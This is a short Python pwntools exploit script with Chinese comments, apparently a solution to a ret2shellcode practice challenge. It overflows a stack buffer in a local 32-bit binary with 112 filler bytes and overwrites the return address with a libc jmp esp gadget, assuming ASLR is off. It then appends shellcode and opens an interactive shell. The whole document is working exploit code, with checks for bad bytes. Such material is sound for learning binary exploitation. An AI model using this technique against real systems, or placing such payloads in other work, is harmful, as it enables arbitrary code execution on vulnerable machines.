#!/usr/bin/env python3
from pwn import *

context(arch='i386', os='linux', log_level='debug')

libc_base = 0xf7d79000          # ASLR 关闭后固定
jmp_esp   = libc_base + 0x151c6d        # = 0xf7ecac6d

shellcode = asm(shellcraft.sh())
print("[*] len(sc) =", len(shellcode), " jmp_esp =", hex(jmp_esp))

assert b'\x00' not in shellcode,  'shellcode 含 0 字节，strncpy 会截断'
assert b'\n' not in shellcode,    'shellcode 含换行，gets 会截断'
assert b'\x00' not in p32(jmp_esp) and b'\n' not in p32(jmp_esp), '返回地址含非法字节'

payload  = b'A' * 112           # 填到 ebp（0x6c）+ 4 覆盖 saved ebp 的位置
payload += p32(jmp_esp)         # ret 后 esp = s+0x74，jmp esp 跳过去
payload += shellcode            # 正好落在 s+0x74

p = process('./ret2shellcode')
p.sendline(payload)
p.interactive()

